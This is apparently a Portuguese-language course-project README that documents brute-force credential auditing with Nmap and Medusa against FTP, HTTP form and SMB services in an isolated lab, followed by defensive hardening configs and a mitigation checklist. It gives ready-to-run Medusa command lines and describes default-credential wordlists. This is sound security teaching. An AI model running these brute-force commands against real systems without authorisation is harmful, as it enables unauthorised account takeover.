# Auditoria de Segurança: Ataques de Força Bruta com Medusa e Kali Linux

![Status](https://img.shields.io/badge/Status-Conclu%C3%ADdo-brightgreen)
![Ambiente](https://img.shields.io/badge/Kali%20Linux-Laborat%C3%B3rio%20Isolado-268BEE?logo=kalilinux&logoColor=white)
![Ferramentas](https://img.shields.io/badge/Nmap%20%7C%20Medusa-Auditoria%20de%20Credenciais-orange)
![Licença](https://img.shields.io/badge/Licen%C3%A7a-MIT-blue)

Projeto prático desenvolvido para o **Curso Santander | Cibersegurança do Zero à Prática** (parceria Santander Open Academy e DIO).

Este repositório documenta, de forma estruturada e reproduzível, como operam ataques de força bruta contra serviços de rede (**FTP**, **Web/HTTP** e **SMB**) em ambiente de laboratório isolado usando **Kali Linux**, **Nmap** e **Medusa**, além de reunir wordlists educacionais, script automatizado com trava de segurança para redes privadas, arquivos de hardening defensivo e um checklist de mitigação e monitoramento.

> **Aviso Ético e Legal:** Todo o conteúdo deste repositório tem finalidade exclusivamente educacional e deve ser aplicado apenas em ambientes virtuais isolados ou ativos com **autorização expressa**. Executar testes de força bruta contra sistemas de terceiros sem permissão é ilegal.

---

## Objetivos de Aprendizagem

- Compreender o funcionamento de ataques de força bruta nos serviços **FTP**, **Web (HTTP)** e **SMB**;
- Aplicar **Kali Linux**, **Nmap** e **Medusa** para auditoria de credenciais em ambiente controlado;
- Documentar metodologia, comandos e configurações técnicas de forma clara e profissional;
- Identificar vulnerabilidades comuns de autenticação e propor contramedidas em camadas;
- Utilizar o **GitHub** como portfólio técnico com documentação, código e configurações defensivas.

---

## Arquitetura do Laboratório Controlado

![Arquitetura do Laboratório Controlado](images/01-arquitetura-laboratorio.png)

| Componente | Sistema / Aplicação | Rede Isolada (Host-Only) | Papel no Cenário |
| :--- | :--- | :---: | :--- |
| **Atacante** | Kali Linux (VM) | `192.168.56.10` | Reconhecimento (Nmap) e auditoria (Medusa) |
| **Alvo** | Metasploitable 2 / DVWA (VM) | `192.168.56.101` | Serviços intencionalmente vulneráveis (FTP, Web, SMB) |
| **Segmento** | Host-Only / NAT Network isolada | `192.168.56.0/24` | Sem rota para a Internet ou rede local externa |

> *Observação:* As imagens da pasta `images/` são diagramas técnicos da topologia, fluxo de auditoria e camadas defensivas. Caso replique o laboratório em outra faixa RFC1918 (ex.: `10.0.2.0/24`), basta informar o novo IP ao script ou nos comandos.

---

## Estrutura do Repositório

```text
desafio-bruteforce-medusa/
├── README.md                          # Documentação técnica principal
├── LICENSE                            # Licença MIT
├── .gitignore                         # Filtro de arquivos locais/temporários
├── docs/
│   └── CHECKLIST_DEFENSIVO.md         # Checklist de prevenção, detecção e resposta
├── wordlists/
│   ├── users.txt                      # Lista educacional de usuários padrão
│   └── passwords.txt                  # Lista educacional de senhas fracas
├── scripts/
│   └── lab_bruteforce_audit.sh        # Script Bash com validação de IP RFC1918
├── configs/
│   ├── fail2ban-jail.local            # Bloqueio automático (sshd, vsftpd, HTTP)
│   ├── vsftpd-hardening.conf          # Endurecimento do serviço FTP (FTPS/TLS)
│   ├── smb-hardening.conf             # Endurecimento Samba/SMB (SMBv3 + assinatura)
│   └── nginx-rate-limit.conf          # Limite de requisições em formulários Web
└── images/
    ├── 01-arquitetura-laboratorio.png # Diagrama da topologia isolada
    ├── 02-fluxo-auditoria.png         # Pipeline técnico em 5 etapas
    └── 03-camadas-mitigacao.png       # Arquitetura de defesa em profundidade
```

---

## Fluxo Metodológico de Execução

![Fluxo Metodológico da Auditoria](images/02-fluxo-auditoria.png)

### 0. Verificação de Ferramentas no Kali Linux

```bash
nmap --version
medusa -V

# Confirmação dos módulos instalados (ftp, smbnt, http e web-form)
medusa -d

# Consulta de parâmetros exatos na versão instalada
medusa -M ftp -q
medusa -M web-form -q
medusa -M smbnt -q
```

### 1. Reconhecimento com Nmap

Identifica se as portas `21` (FTP), `80` (HTTP) e `445` (SMB) estão expostas e coleta versões de serviço:

```bash
ping -c 3 192.168.56.101
nmap -sV -sC -p 21,80,445 192.168.56.101 -oN 01-nmap-scan.txt
```

### 2. Wordlists Educacionais

As listas incluídas em `wordlists/` são enxutas e destinadas exclusivamente a laboratório:
- `wordlists/users.txt` — 12 contas padrão recorrentes (`admin`, `root`, `msfadmin`, `user`, `ftp`, `guest`, entre outras).
- `wordlists/passwords.txt` — 18 senhas fracas conhecidas (`123456`, `password`, `admin`, `msfadmin`, `qwerty`, etc.).

Para testes estendidos dentro do Kali Linux (sem versionar arquivos gigantes no GitHub), recomenda-se extrair um recorte controlado da `/usr/share/wordlists/rockyou.txt` (já listada no `.gitignore`).

### 3. Auditoria de FTP (Porta 21)

```bash
medusa -h 192.168.56.101   -U wordlists/users.txt   -P wordlists/passwords.txt   -M ftp -t 4 -f -v 4   -O 02-medusa-ftp.txt
```

### 4. Auditoria Web / HTTP (Porta 80)

**Formulário HTML (ex.: DVWA — módulo `web-form`):**

```bash
medusa -h 192.168.56.101   -U wordlists/users.txt   -P wordlists/passwords.txt   -M web-form   -m FORM:"dvwa/vulnerabilities/brute/"   -m DENY-SIGNAL:"Username and/or password incorrect."   -m FORM-DATA:"get?username=^USER^&password=^PASS^&Login=Login"   -t 4 -f -v 4   -O 03-medusa-web.txt
```

> *Nota técnica:* Páginas autenticadas do DVWA exigem cookies de sessão (`PHPSESSID` e `security=low`) e, em níveis mais altos, token anti-CSRF (`user_token`). Em aplicações com **HTTP Basic/Digest Auth**, utilize o módulo `http`:
> ```bash
> medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M http -m DIR:/area-protegida/ -t 4 -f -v 4
> ```

### 5. Auditoria SMB (Porta 445)

```bash
medusa -h 192.168.56.101   -U wordlists/users.txt   -P wordlists/passwords.txt   -M smbnt -t 4 -f -v 4   -O 04-medusa-smb.txt
```

**Legenda das principais flags do Medusa:**
- `-h` — IP do alvo autorizado;
- `-U` / `-P` — wordlists de usuários e senhas;
- `-M` — módulo do protocolo alvo (`ftp`, `web-form`, `http`, `smbnt`);
- `-t 4` — número de threads simultâneas;
- `-f` — interrompe tentativas para um usuário ao localizar credencial válida;
- `-v 4` — nível de verbosidade no terminal;
- `-O` — gravação da saída em arquivo de log.

### 6. Execução Automatizada via Script Auxiliar

O script `scripts/lab_bruteforce_audit.sh` encapsula o fluxo de reconhecimento (Nmap) e auditoria (FTP e SMB), com duas travas de segurança: validação estrita de faixa privada **RFC1918** (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`) e confirmação interativa antes de disparar os testes.

```bash
chmod +x scripts/lab_bruteforce_audit.sh
./scripts/lab_bruteforce_audit.sh 192.168.56.101
```

---

## Matriz Técnica de Vetores Avaliados

Resumo de referência dos três serviços cobertos pelo projeto e do comportamento típico encontrado em ambientes vulneráveis de laboratório (ex.: Metasploitable 2 e DVWA):

| Serviço | Porta / Protocolo | Módulo Medusa | Vulnerabilidade Típica | Risco | Impacto Principal |
| :--- | :---: | :---: | :--- | :---: | :--- |
| **FTP** | `21/TCP` | `ftp` | Credenciais padrão, ausência de bloqueio e tráfego em texto claro | **Alto** | Exposição de credenciais em trânsito e leitura/escrita indevida de arquivos |
| **Web (HTTP)** | `80/TCP` | `web-form` / `http` | Ausência de *rate limiting*, CAPTCHA, bloqueio e MFA em tela de login | **Alto** | Acesso não autorizado ao painel administrativo e comprometimento da aplicação |
| **SMB** | `445/TCP` | `smbnt` | Senhas fracas, SMBv1 habilitado e compartilhamentos expostos sem restrição | **Crítico** | Acesso a arquivos sensíveis e movimentação lateral na rede interna |

---

## Estratégia de Mitigação e Defesa em Profundidade

![Camadas de Mitigação e Defesa em Profundidade](images/03-camadas-mitigacao.png)

Os arquivos prontos de referência na pasta `configs/` traduzem as recomendações diretamente em configuração defensiva:

1. **Bloqueio automático contra força bruta (`configs/fail2ban-jail.local`):** monitora falhas repetidas em `sshd`, `vsftpd`, `apache-auth` e `nginx-http-auth` (`maxretry = 5` em `10m`) com incremento progressivo do tempo de banimento.
2. **Endurecimento de FTP (`configs/vsftpd-hardening.conf`):** desabilita login anônimo, isola usuários em `chroot`, limita tentativas por sessão (`max_login_fails = 3`), ativa logs detalhados e exige TLS. *Recomendação prioritária:* substituir FTP por **SFTP** (SSH com chave criptográfica).
3. **Endurecimento de SMB (`configs/smb-hardening.conf`):** desativa protocolos legados (SMBv1/SMBv2), exige **SMBv3** com assinatura de pacotes, bloqueia acesso *guest* e restringe acesso por sub-rede autorizada.
4. **Proteção de login Web (`configs/nginx-rate-limit.conf`):** aplica *rate limiting* por IP (`limit_req_zone`) em rotas de autenticação para inviabilizar tentativas massivas automatizadas, complementar a **MFA**, CAPTCHA e bloqueio de conta.
5. **Visibilidade contínua (`docs/CHECKLIST_DEFENSIVO.md`):** checklist completo de prevenção, correlação de logs em **SIEM** (ex.: Wazuh, Elastic/ELK) e resposta a incidentes.

---

## Referências Oficiais

- [Kali Linux — Documentação Oficial](https://www.kali.org/docs/)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Medusa — Documentação Oficial](https://foofus.net/goons/jmk/medusa/medusa.html)
- [Nmap — Manual Oficial](https://nmap.org/book/man.html)
- [Documentação do GitHub](https://docs.github.com/pt)
- [Guia de Sintaxe Markdown do GitHub](https://docs.github.com/pt/get-started/writing-on-github)

---

## Autoria e Licença

Desenvolvido por **Laís Cristina Santos** como entrega do desafio prático do **Curso Santander | Cibersegurança do Zero à Prática** (Santander Open Academy / DIO).

Distribuído sob a licença [MIT](LICENSE).
